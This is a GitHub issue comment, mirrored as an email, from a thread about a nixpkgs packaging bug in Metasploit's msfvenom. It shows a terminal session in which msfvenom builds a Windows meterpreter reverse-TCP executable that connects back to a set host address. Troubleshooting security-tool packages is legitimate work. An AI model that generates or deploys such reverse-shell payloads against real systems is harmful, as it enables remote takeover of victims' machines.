From: "makefu" <makefu@users.noreply.github.com>
To: nixpkgs@nixlore.dev
Subject: Re: Metasploit: msfvenom - Error: unloadable payload
Date: Thu, 21 Sep 2023 21:18:52 +0000
Message-ID: <256419.c1730316084@nixpkgs.nixlore.dev>
In-Reply-To: <256419@nixpkgs.nixlore.dev>
References: <256419@nixpkgs.nixlore.dev>
List-Id: <nixpkgs.nixlore.dev>
X-GitHub-URL: https://github.com/NixOS/nixpkgs/issues/256419#issuecomment-1730316084
X-GitHub-Login: makefu
MIME-Version: 1.0
Content-Type: text/plain; charset=UTF-8
Content-Transfer-Encoding: 8bit

for me the code in your "expected behavior" results in this:
```
~ nix-shell -p metasploit
[nix-shell:~]$ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.15.62 -f exe -o payload.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 510 bytes
Final size of exe file: 7168 bytes
Saved as: payload.exe

```
